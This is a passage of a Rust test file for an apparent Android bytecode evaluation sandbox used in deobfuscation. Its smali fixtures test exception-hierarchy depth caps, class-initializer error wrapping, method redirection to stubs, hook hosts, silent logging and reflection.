    .catch Ljava/io/IOException; {:try_start .. :try_end} :io
    .catchall {:try_start .. :try_end} :all
    :io
    move-exception v0
    const-string v0, "io"
    return-object v0
    :all
    move-exception v0
    const-string v0, "all"
    return-object v0
.end method
"#;

#[test]
fn m5_and_m8_unknown_exception_subtype_and_deep_superclass_chain_fail_closed() {
    // Unknown external superclass must fail closed (Refused) instead of skipping IOException
    // into catchall.
    with_smali(&[("MysterySub.smali", M5_UNKNOWN_SMALI)], |p| {
        let lift = lift_fn(p);
        let m = find_method(
            p,
            "Ltest/MysterySub;",
            "catchUnknownAgainstIo",
            "()Ljava/lang/String;",
        );
        let resp = eval_sandbox(p, &lift, None, None, &base_req(m, vec![]));
        assert_eq!(resp.status, EvalStatus::Refused, "{resp:?}");
        assert!(
            resp.refusal
                .as_deref()
                .is_some_and(|r| r.contains("unknown exception subtype")),
            "expected unknown exception subtype refusal, got {:?}",
            resp.refusal
        );
    })
    .expect("smali test ran");

    // Superclass walk capped at 64 hops in exception matching (M8).
    let mut sources: Vec<(String, String)> = Vec::new();
    sources.push((
        "E0.smali".to_owned(),
        ".class public Ldeep/E0;\n.super Lorg/unknown/ExtBase;\n.method public constructor <init>()V\n    .registers 1\n    invoke-direct {p0}, Ljava/lang/Object;-><init>()V\n    return-void\n.end method\n".to_owned(),
    ));
    for i in 1..=66 {
        let prev = i - 1;
        let extra = if i == 66 {
            "\n.method public static testCatch()Ljava/lang/String;\n    .registers 1\n    :try_start\n    new-instance v0, Ldeep/E66;\n    invoke-direct {v0}, Ldeep/E66;-><init>()V\n    throw v0\n    :try_end\n    .catch Ljava/io/IOException; {:try_start .. :try_end} :io\n    .catchall {:try_start .. :try_end} :all\n    :io\n    move-exception v0\n    const-string v0, \"io\"\n    return-object v0\n    :all\n    move-exception v0\n    const-string v0, \"all\"\n    return-object v0\n.end method\n"
        } else {
            ""
        };
        sources.push((
            format!("E{i}.smali"),
            format!(
                ".class public Ldeep/E{i};\n.super Ldeep/E{prev};\n.method public constructor <init>()V\n    .registers 1\n    invoke-direct {{p0}}, Ljava/lang/Object;-><init>()V\n    return-void\n.end method\n{extra}"
            ),
        ));
    }
    let refs: Vec<(&str, &str)> = sources
        .iter()
        .map(|(n, s)| (n.as_str(), s.as_str()))
        .collect();
    with_smali(&refs, |p| {
        let lift = lift_fn(p);
        let m = find_method(p, "Ldeep/E66;", "testCatch", "()Ljava/lang/String;");
        // 1. In Sandbox, `E66` itself has 66 program superclasses -> `ensure_clinit` depth cap (M7).
        let resp = eval_sandbox(p, &lift, None, None, &base_req(m, vec![]));
        assert_eq!(resp.status, EvalStatus::Refused, "{resp:?}");
        assert!(
            resp.refusal.as_deref().is_some_and(|r| r.contains("depth")),
            "expected clinit depth refusal, got {:?}",
            resp.refusal
        );
    })
    .expect("smali test ran");

    // 2. Superclass walk capped at 64 hops & fuel-charged in exception matching (M8):
    //    Load a 66-deep program exception hierarchy extending `java.lang.Exception` WITHOUT a
    //    framework classset so `program.is_subtype` returns `Subtype::Unknown` and
    //    `exception_subtype` walks the chain, charging 1 fuel per hop and failing closed past
    //    64 hops.
    let mut exc_sources: Vec<(String, String)> = Vec::new();
    exc_sources.push((
        "D0.smali".to_owned(),
        ".class public Ldeep2/D0;\n.super Ljava/lang/Exception;\n".to_owned(),
    ));
    for i in 1..=66 {
        let prev = i - 1;
        let extra = if i == 66 {
            "\n.method public constructor <init>()V\n    .registers 1\n    return-void\n.end method\n\n.method public static testCatch()Ljava/lang/String;\n    .registers 1\n    :try_start\n    new-instance v0, Ldeep2/D66;\n    invoke-direct {v0}, Ldeep2/D66;-><init>()V\n    throw v0\n    :try_end\n    .catch Ljava/io/IOException; {:try_start .. :try_end} :io\n    .catchall {:try_start .. :try_end} :all\n    :io\n    move-exception v0\n    const-string v0, \"io\"\n    return-object v0\n    :all\n    move-exception v0\n    const-string v0, \"all\"\n    return-object v0\n.end method\n"
        } else {
            ""
        };
        exc_sources.push((
            format!("D{i}.smali"),
            format!(".class public Ldeep2/D{i};\n.super Ldeep2/D{prev};\n{extra}"),
        ));
    }
    let exc_refs: Vec<(&str, &str)> = exc_sources
        .iter()
        .map(|(n, s)| (n.as_str(), s.as_str()))
        .collect();
    if let Some(bytes) = assemble(&exc_refs, 26) {
        let artifact = Artifact::from_bytes("classes.dex", Bytes::from(bytes)).expect("artifact");
        let entries = artifact.dex_entries().expect("entries");
        let mut p = Program::new();
        for entry in &entries {
            p.add_dex_with(
                &entry.to_string(),
                entry.open().expect("dex"),
                Role::Primary,
                entry.is_art_loadable(),
            )
            .expect("add dex");
        }
        p.finish().expect("finish");
        let lift = lift_fn(&p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions::default();
        let cx = EvalCx {
            program: &p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        };
        let mut ev = Evaluator::new(cx);
        let m = find_method(&p, "Ldeep2/D66;", "testCatch", "()Ljava/lang/String;");
        let out = ev.call(
            &RootCall {
                site: m,
                kind: InvokeKind::Static,
                method: m,
                args: vec![],
            },
            &mut Fuel::new(200_000),
        );
        let err = out
            .result
            .expect_err("66-deep exception hierarchy must fail closed at 64-hop cap");
        assert_eq!(err.reason, Reason::Unmodelled);
        assert_eq!(err.detail, "exception superclass depth");
    }
}

// =========================================================================
// 12. M7 & m2 — ExceptionInInitializerError Wrapping & Clinit Failure State
// =========================================================================

const CLINIT_ERR_SMALI: &str = r".class public Ltest/BrokenClinit;
.super Ljava/lang/Object;

.field public static VAL:I

.method static constructor <clinit>()V
    .registers 2
    const/4 v0, 0x1
    const/4 v1, 0x0
    div-int v0, v0, v1
    sput v0, Ltest/BrokenClinit;->VAL:I
    return-void
.end method

.method public static touch()I
    .registers 1
    sget v0, Ltest/BrokenClinit;->VAL:I
    return v0
.end method
";

const CLINIT_SUB_SMALI: &str = r".class public Ltest/SubOfBroken;
.super Ltest/BrokenClinit;

.field public static SUB_VAL:I

.method public static touchSub()I
    .registers 1
    sget v0, Ltest/SubOfBroken;->SUB_VAL:I
    return v0
.end method
";

const CLINIT_HARD_ERR_SMALI: &str = r#".class public Ltest/HardErrClinit;
.super Ljava/lang/Object;

.field public static VAL:I

.method static constructor <clinit>()V
    .registers 2
    new-instance v0, Ljava/lang/Error;
    const-string v1, "hard-error"
    invoke-direct {v0, v1}, Ljava/lang/Error;-><init>(Ljava/lang/String;)V
    throw v0
.end method

.method public static touch()I
    .registers 1
    sget v0, Ltest/HardErrClinit;->VAL:I
    return v0
.end method
"#;

const CLINIT_DRIVER_SMALI: &str = r#".class public Ltest/ClinitDriver;
.super Ljava/lang/Object;

.method public static catchEiieAndRetry()Ljava/lang/String;
    .registers 3
    :try_start1
    invoke-static {}, Ltest/BrokenClinit;->touch()I
    :try_end1
    .catch Ljava/lang/ExceptionInInitializerError; {:try_start1 .. :try_end1} :eiie
    const-string v0, "NO_EIIE"
    return-object v0
    :eiie
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getCause()Ljava/lang/Throwable;
    move-result-object v1
    instance-of v1, v1, Ljava/lang/ArithmeticException;
    if-eqz v1, :bad_cause

    :try_start2
    invoke-static {}, Ltest/BrokenClinit;->touch()I
    :try_end2
    .catch Ljava/lang/NoClassDefFoundError; {:try_start2 .. :try_end2} :ncdfe
    const-string v0, "NO_NCDFE"
    return-object v0
    :ncdfe
    move-exception v0
    const-string v0, "EIIE_THEN_NCDFE"
    return-object v0
    :bad_cause
    const-string v0, "BAD_CAUSE"
    return-object v0
.end method

.method public static subFailsThenNcdfe()Ljava/lang/String;
    .registers 2
    :try_start1
    invoke-static {}, Ltest/SubOfBroken;->touchSub()I
    :try_end1
    .catch Ljava/lang/ExceptionInInitializerError; {:try_start1 .. :try_end1} :eiie
    const-string v0, "NO_EIIE"
    return-object v0
    :eiie
    move-exception v0
    :try_start2
    invoke-static {}, Ltest/SubOfBroken;->touchSub()I
    :try_end2
    .catch Ljava/lang/NoClassDefFoundError; {:try_start2 .. :try_end2} :ncdfe
    const-string v0, "STUCK_OR_NO_NCDFE"
    return-object v0
    :ncdfe
    move-exception v0
    const-string v0, "SUB_FAILED_PROPERLY"
    return-object v0
.end method

.method public static hardErrorNotWrapped()Ljava/lang/String;
    .registers 2
    :try_start
    invoke-static {}, Ltest/HardErrClinit;->touch()I
    :try_end
    .catch Ljava/lang/ExceptionInInitializerError; {:try_start .. :try_end} :eiie
    .catch Ljava/lang/Error; {:try_start .. :try_end} :err
    const-string v0, "NO_THROW"
    return-object v0
    :eiie
    move-exception v0
    const-string v0, "WRONGLY_WRAPPED"
    return-object v0
    :err
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn m7_and_m2_clinit_wraps_non_error_in_eiie_and_marks_failed() {
    with_smali(
        &[
            ("BrokenClinit.smali", CLINIT_ERR_SMALI),
            ("SubOfBroken.smali", CLINIT_SUB_SMALI),
            ("HardErrClinit.smali", CLINIT_HARD_ERR_SMALI),
            ("ClinitDriver.smali", CLINIT_DRIVER_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);

            let m1 = find_method(
                p,
                "Ltest/ClinitDriver;",
                "catchEiieAndRetry",
                "()Ljava/lang/String;",
            );
            let r1 = eval_sandbox(p, &lift, None, None, &base_req(m1, vec![]));
            assert_eq!(r1.status, EvalStatus::Returned, "{r1:?}");
            assert_eq!(wire_text(r1.value.as_ref().unwrap()), "EIIE_THEN_NCDFE");

            let m2 = find_method(
                p,
                "Ltest/ClinitDriver;",
                "subFailsThenNcdfe",
                "()Ljava/lang/String;",
            );
            let r2 = eval_sandbox(p, &lift, None, None, &base_req(m2, vec![]));
            assert_eq!(r2.status, EvalStatus::Returned, "{r2:?}");
            assert_eq!(wire_text(r2.value.as_ref().unwrap()), "SUB_FAILED_PROPERLY");

            let m3 = find_method(
                p,
                "Ltest/ClinitDriver;",
                "hardErrorNotWrapped",
                "()Ljava/lang/String;",
            );
            let r3 = eval_sandbox(p, &lift, None, None, &base_req(m3, vec![]));
            assert_eq!(r3.status, EvalStatus::Returned, "{r3:?}");
            assert_eq!(wire_text(r3.value.as_ref().unwrap()), "hard-error");

            // Uncaught at root reports ExceptionInInitializerError.
            let m_root = find_method(p, "Ltest/BrokenClinit;", "touch", "()I");
            let r4 = eval_sandbox(p, &lift, None, None, &base_req(m_root, vec![]));
            assert_eq!(r4.status, EvalStatus::Threw, "{r4:?}");
            assert_eq!(
                r4.threw_class.as_deref(),
                Some("Ljava/lang/ExceptionInInitializerError;")
            );
        },
    )
    .expect("smali test ran");
}

// =========================================================================
// Wave 11A-2: MethodWire, SandboxHookHost, Silent Logging, Reflection, MissingEnv
// =========================================================================

const METHOD_WIRE_SMALI: &str = r#".class public Ltest/WireTarget;
.super Ljava/lang/Object;

.field public base:I

.method public constructor <init>(I)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput p1, p0, Ltest/WireTarget;->base:I
    return-void
.end method

.method public static compute(I)I
    .registers 2
    add-int/lit8 v0, p0, 0xa
    return v0
.end method

.method public static callCompute(I)I
    .registers 2
    invoke-static {p0}, Ltest/WireTarget;->compute(I)I
    move-result v0
    return v0
.end method

.method public static hookReplace(I)I
    .registers 2
    mul-int/lit8 v0, p0, 0x3
    return v0
.end method

.method public static hookWrapOriginal(I)I
    .registers 2
    invoke-static {p0}, Ltest/WireTarget;->compute(I)I
    move-result v0
    mul-int/lit8 v0, v0, 0x2
    return v0
.end method

.method public addBase(I)I
    .registers 3
    iget v0, p0, Ltest/WireTarget;->base:I
    add-int/2addr v0, p1
    return v0
.end method

.method public static staticInstanceHook(Ltest/WireTarget;I)I
    .registers 3
    invoke-virtual {p0, p1}, Ltest/WireTarget;->addBase(I)I
    move-result v0
    add-int/lit8 v0, v0, 0x64
    return v0
.end method

.method public static runInstance(II)I
    .registers 4
    new-instance v0, Ltest/WireTarget;
    invoke-direct {v0, p0}, Ltest/WireTarget;-><init>(I)V
    invoke-virtual {v0, p1}, Ltest/WireTarget;->addBase(I)I
    move-result v1
    return v1
.end method

.method public static native nativeSecret()Ljava/lang/String;
.end method

.method public static fakeNativeSecret()Ljava/lang/String;
    .registers 1
    const-string v0, "wired-native-key"
    return-object v0
.end method

.method public static callNative()Ljava/lang/String;
    .registers 1
    invoke-static {}, Ltest/WireTarget;->nativeSecret()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static fakeSettingsGetString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;
    .registers 3
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "wired:"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static readAndroidId()Ljava/lang/String;
    .registers 2
    const/4 v0, 0x0
    const-string v1, "android_id"
    invoke-static {v0, v1}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w11a_method_wire_redirects_program_native_framework_and_reentry() {
    with_smali(&[("WireTarget.smali", METHOD_WIRE_SMALI)], |p| {
        let lift = lift_fn(p);

        // 1. Direct static redirect: compute(5) -> hookReplace(5) = 15 (original is 15? wait: 5+10=15 vs 5*3=15; use 7: 7+10=17 vs 7*3=21).
        let m_call = find_method(p, "Ltest/WireTarget;", "callCompute", "(I)I");
        let rep_orig = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_call, vec![WireValue::Int(7)])),
        );
        assert_eq!(rep_orig.response.status, EvalStatus::Returned);
        assert_eq!(rep_orig.response.value, Some(WireValue::Int(17)));

        let rep_wired = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_call, vec![WireValue::Int(7)])).with_method_wire(
                MethodWire::new(
                    MemberKey::new("Ltest/WireTarget;", "compute", "(I)I"),
                    MemberKey::new("Ltest/WireTarget;", "hookReplace", "(I)I"),
                ),
            ),
        );
        assert_eq!(rep_wired.response.status, EvalStatus::Returned);
        assert_eq!(rep_wired.response.value, Some(WireValue::Int(21)));

        // 2. Re-entry guard: hookWrapOriginal calls original compute(7)=17, then doubles -> 34.
        let rep_reentry = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_call, vec![WireValue::Int(7)])).with_method_wire(
                MethodWire::new(
                    MemberKey::new("Ltest/WireTarget;", "compute", "(I)I"),
                    MemberKey::new("Ltest/WireTarget;", "hookWrapOriginal", "(I)I"),
                ),
            ),
        );
        assert_eq!(
            rep_reentry.response.status,
            EvalStatus::Returned,
            "{rep_reentry:?}"
        );
        assert_eq!(rep_reentry.response.value, Some(WireValue::Int(34)));

        // 3. Instance method (I)I wired to static helper (Ltest/WireTarget;I)I taking `this` as arg 0
        //    AND calling back into original instance method! (base=10, arg=5 -> 15 + 100 = 115).
        let m_inst = find_method(p, "Ltest/WireTarget;", "runInstance", "(II)I");
        let rep_inst = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(
                m_inst,
                vec![WireValue::Int(10), WireValue::Int(5)],
            ))
            .with_method_wire(MethodWire::new(
                MemberKey::new("Ltest/WireTarget;", "addBase", "(I)I"),
                MemberKey::new(
                    "Ltest/WireTarget;",
                    "staticInstanceHook",
                    "(Ltest/WireTarget;I)I",
                ),
            )),
        );
        assert_eq!(
            rep_inst.response.status,
            EvalStatus::Returned,
            "{rep_inst:?}"
        );
        assert_eq!(rep_inst.response.value, Some(WireValue::Int(115)));

        // 4. Native method redirected to a program helper.
        let m_native = find_method(p, "Ltest/WireTarget;", "callNative", "()Ljava/lang/String;");
        let rep_native = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_native, vec![])).with_method_wire(MethodWire::new(
                MemberKey::new("Ltest/WireTarget;", "nativeSecret", "()Ljava/lang/String;"),
                MemberKey::new(
                    "Ltest/WireTarget;",
                    "fakeNativeSecret",
                    "()Ljava/lang/String;",
                ),
            )),
        );
        assert_eq!(
            rep_native.response.status,
            EvalStatus::Returned,
            "{rep_native:?}"
        );
        assert_eq!(
            wire_text(rep_native.response.value.as_ref().unwrap()),
            "wired-native-key"
        );
        assert!(rep_native.missing_env.is_empty());

        // 5. Unmodelled framework method redirected to a program helper.
        let m_fw = find_method(
            p,
            "Ltest/WireTarget;",
            "readAndroidId",
            "()Ljava/lang/String;",
        );
        let rep_fw = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_fw, vec![])).with_method_wire(MethodWire::new(
                MemberKey::new(
                    "Landroid/provider/Settings$Secure;",
                    "getString",
                    "(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;",
                ),
                MemberKey::new(
                    "Ltest/WireTarget;",
                    "fakeSettingsGetString",
                    "(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;",
                ),
            )),
        );
        assert_eq!(rep_fw.response.status, EvalStatus::Returned, "{rep_fw:?}");
        assert_eq!(
            wire_text(rep_fw.response.value.as_ref().unwrap()),
            "wired:android_id"
        );
        assert!(rep_fw.missing_env.is_empty());
    })
    .expect("smali test ran");
}

const HOOK_HOST_SMALI: &str = r#".class public Ltest/Hooked;
.super Ljava/lang/Object;

.method public static inner(Ljava/lang/String;)Ljava/lang/String;
    .registers 2
    const-string v0, "real:"
    invoke-virtual {v0, p0}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static outer(Ljava/lang/String;)Ljava/lang/String;
    .registers 2
    :try_start
    invoke-static {p0}, Ltest/Hooked;->inner(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
    :try_end
    .catch Ljava/lang/IllegalStateException; {:try_start .. :try_end} :caught
    :caught
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w11a_sandbox_hook_host_return_proceed_throw_and_evaluator_builder() {
    struct ScriptHost<'a> {
        mode: &'static str,
        seen: &'a mut Vec<String>,
    }

    impl SandboxHookHost for ScriptHost<'_> {
        fn on_call(&mut self, call: &HookCall) -> Result<HookAction, Refusal> {
            self.seen.push(format!("{}->{}", call.class, call.name));
            if call.class == "Ltest/Hooked;" && call.name == "inner" {
                match self.mode {
                    "return" => Ok(HookAction::Return(Some(WireValue::string("hooked-val")))),
                    "throw_caught" => Ok(HookAction::Throw {
                        class: "Ljava/lang/IllegalStateException;".to_owned(),
                        message: Some("hook-caught-msg".to_owned()),
                    }),
                    "throw_uncaught" => Ok(HookAction::Throw {
                        class: "Ljava/lang/SecurityException;".to_owned(),
                        message: Some("hook-denied".to_owned()),
                    }),
                    _ => Ok(HookAction::Proceed),
                }
            } else {
                Ok(HookAction::Proceed)
            }
        }
    }

    with_smali(&[("Hooked.smali", HOOK_HOST_SMALI)], |p| {
        let lift = lift_fn(p);
        let m_outer = find_method(
            p,
            "Ltest/Hooked;",
            "outer",
            "(Ljava/lang/String;)Ljava/lang/String;",
        );

        // 1. HookAction::Return
        let mut seen = Vec::new();
        let mut host = ScriptHost {
            mode: "return",
            seen: &mut seen,
        };
        let rep = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_outer, vec![WireValue::string("x")]))
                .with_hook_host(&mut host),
        );
        assert_eq!(rep.response.status, EvalStatus::Returned);
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "hooked-val"
        );
        assert!(seen.iter().any(|s| s == "Ltest/Hooked;->inner"));

        // 2. HookAction::Proceed
        let mut seen2 = Vec::new();
        let mut host2 = ScriptHost {
            mode: "proceed",
            seen: &mut seen2,
        };
        let rep2 = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_outer, vec![WireValue::string("abc")]))
                .with_hook_host(&mut host2),
        );
        assert_eq!(rep2.response.status, EvalStatus::Returned);
        assert_eq!(wire_text(rep2.response.value.as_ref().unwrap()), "real:abc");

        // 3. HookAction::Throw caught by DEX try/catch
        let mut seen3 = Vec::new();
        let mut host3 = ScriptHost {
            mode: "throw_caught",
            seen: &mut seen3,
        };
        let rep3 = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_outer, vec![WireValue::string("x")]))
                .with_hook_host(&mut host3),
        );
        assert_eq!(rep3.response.status, EvalStatus::Returned, "{rep3:?}");
        assert_eq!(
            wire_text(rep3.response.value.as_ref().unwrap()),
            "hook-caught-msg"
        );

        // 4. HookAction::Throw uncaught -> EvalStatus::Threw
        let mut seen4 = Vec::new();
        let mut host4 = ScriptHost {
            mode: "throw_uncaught",
            seen: &mut seen4,
        };
        let rep4 = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_outer, vec![WireValue::string("x")]))
                .with_hook_host(&mut host4),
        );
        assert_eq!(rep4.response.status, EvalStatus::Threw, "{rep4:?}");
        assert_eq!(
            rep4.response.threw_class.as_deref(),
            Some("Ljava/lang/SecurityException;")
        );
        assert_eq!(rep4.response.threw_message.as_deref(), Some("hook-denied"));

        // 5. Direct Evaluator::with_hook_host builder in Sandbox mode.
        let facts = EvalFacts::new();
        let opts = DeobfOptions::default();
        let cx = EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        };
        let mut seen5 = Vec::new();
        let mut host5 = ScriptHost {
            mode: "return",
            seen: &mut seen5,
        };
        let mut ev = Evaluator::new(cx).with_hook_host(&mut host5);
        ev.set_policy(VmPolicy::sandbox());
        let mut fuel = Fuel::new(100_000);
        let outcome = ev.call(
            &RootCall {
                site: m_outer,
                kind: InvokeKind::Static,
                method: m_outer,
                args: vec![CallArg::new(WireValue::string("z"))],
            },
            &mut fuel,
        );
        match outcome.result {
            Ok(Returned::Value { value, .. }) => assert_eq!(wire_text(&value), "hooked-val"),
            other => panic!("expected hooked-val, got {other:?}"),
        }
    })
    .expect("smali test ran");
}

const SILENT_LOG_SMALI: &str = r#".class public Ltest/Logging;
.super Ljava/lang/Object;

.method public static logAndDecrypt()Ljava/lang/String;
    .registers 4
    const-string v0, "TAG"
    const-string v1, "msg"
    invoke-static {v0, v1}, Landroid/util/Log;->v(Ljava/lang/String;Ljava/lang/String;)I
    invoke-static {v0, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I
    move-result v2
    invoke-static {v0, v1}, Landroid/util/Log;->i(Ljava/lang/String;Ljava/lang/String;)I
    invoke-static {v0, v1}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I
    invoke-static {v0, v1}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;)I
    invoke-static {v0, v1}, Landroid/util/Log;->wtf(Ljava/lang/String;Ljava/lang/String;)I
    const/4 v3, 0x3
    invoke-static {v3, v0, v1}, Landroid/util/Log;->println(ILjava/lang/String;Ljava/lang/String;)I
    invoke-static {v0, v3}, Landroid/util/Log;->isLoggable(Ljava/lang/String;I)Z
    move-result v3
    new-instance v3, Ljava/lang/RuntimeException;
    const-string v1, "trace-test"
    invoke-direct {v3, v1}, Ljava/lang/RuntimeException;-><init>(Ljava/lang/String;)V
    invoke-static {v3}, Landroid/util/Log;->getStackTraceString(Ljava/lang/Throwable;)Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v3}, Ljava/lang/Throwable;->printStackTrace()V
    sget-object v0, Ljava/lang/System;->out:Ljava/io/PrintStream;
    const-string v3, "hello stdout"
    invoke-virtual {v0, v3}, Ljava/io/PrintStream;->println(Ljava/lang/String;)V
    invoke-virtual {v0}, Ljava/io/PrintStream;->flush()V
    sget-object v0, Ljava/lang/System;->err:Ljava/io/PrintStream;
    const/4 v3, 0x0
    invoke-virtual {v0, v1, v3}, Ljava/io/PrintStream;->printf(Ljava/lang/String;[Ljava/lang/Object;)Ljava/io/PrintStream;
    move-result-object v0
    invoke-virtual {v0}, Ljava/io/PrintStream;->println()V
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v3, "ok:"
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static onlyLogD()I
    .registers 2
    const-string v0, "TAG"
    const-string v1, "hi"
    invoke-static {v0, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I
    move-result v0
    return v0
.end method
"#;

#[test]
fn w11a_silent_logging_defaults_mock_override_and_pure_fold_isolation() {
    with_smali(&[("Logging.smali", SILENT_LOG_SMALI)], |p| {
        let lift = lift_fn(p);
        let m = find_method(p, "Ltest/Logging;", "logAndDecrypt", "()Ljava/lang/String;");

        // 1. Default SandboxPolicy has silent_logging = true -> runs cleanly with zero mocks.
        let rep = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m, vec![])),
        );
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), "ok:0");
        assert!(rep.missing_env.is_empty());

        // 2. Explicit user --mock on Log.d overrides silent stub!
        let mut req_mocked = base_req(m, vec![]);
        req_mocked.mocks.push(EvalMock {
            member: MemberRef::new(
                "Landroid/util/Log;",
                "d",
                "(Ljava/lang/String;Ljava/lang/String;)I",
            ),
            return_value: WireValue::Int(42),
        });
        let rep_mocked = eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(req_mocked));
        assert_eq!(
            rep_mocked.response.status,
            EvalStatus::Returned,
            "{rep_mocked:?}"
        );
        assert_eq!(
            wire_text(rep_mocked.response.value.as_ref().unwrap()),
            "ok:42"
        );

        // 3. Disabling silent_logging causes Log.d to refuse and report MissingEnv.
        let m_log_d = find_method(p, "Ltest/Logging;", "onlyLogD", "()I");
        let rep_strict = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(base_req(m_log_d, vec![])).with_silent_logging(false),
        );
        assert_eq!(rep_strict.response.status, EvalStatus::Refused);
        assert!(rep_strict.missing_env.iter().any(|e| {
            e.kind == MissingEnvKind::Method && e.class == "Landroid/util/Log;" && e.name == "d"
        }));

        // 4. PureFold is 100% untouched: Log.d still refuses in PureFold!
        let facts = EvalFacts::new();
        let opts = DeobfOptions::default();
        let cx = EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        };
        let mut ev = Evaluator::new(cx);
        let mut fuel = Fuel::new(100_000);
        let pf = ev.call(
            &RootCall {
                site: m_log_d,
                kind: InvokeKind::Static,
                method: m_log_d,
                args: vec![],
            },
            &mut fuel,
        );
        assert!(
            matches!(pf.result, Err(r) if r.reason == Reason::Unmodelled),
            "PureFold must still refuse Log.d, got {:?}",
            pf.result
        );
    })
    .expect("smali test ran");
}

const REFLECT_BASE_SMALI: &str = r#".class public Ltest/ReflBase;
.super Ljava/lang/Object;

.field public basePub:I
.field private basePriv:Ljava/lang/String;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public inheritedPub()Ljava/lang/String;
    .registers 1
    const-string v0, "base"
    return-object v0
.end method

.method private inheritedPriv()V
    .registers 1
    return-void
.end method
"#;

const REFLECT_SUB_SMALI: &str = r##".class public Ltest/ReflSub;
.super Ltest/ReflBase;

.field public static final TAG:Ljava/lang/String; = "sub"
.field private secret:I

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ltest/ReflBase;-><init>()V
    return-void
.end method

.method public static alpha(ILjava/lang/String;)Z
    .registers 3
    const/4 v0, 0x1
    return v0
.end method

.method private hidden()V
    .registers 1
    return-void
.end method

.method public static inspectDeclaredMethods()Ljava/lang/String;
    .registers 6
    const-class v0, Ltest/ReflSub;
    invoke-virtual {v0}, Ljava/lang/Class;->getDeclaredMethods()[Ljava/lang/reflect/Method;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    array-length v2, v0
    const/4 v3, 0x0
    :loop
    if-ge v3, v2, :done
    aget-object v4, v0, v3
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, ":"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/reflect/Method;->getReturnType()Ljava/lang/Class;
    move-result-object v5
    invoke-virtual {v5}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "/"
    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
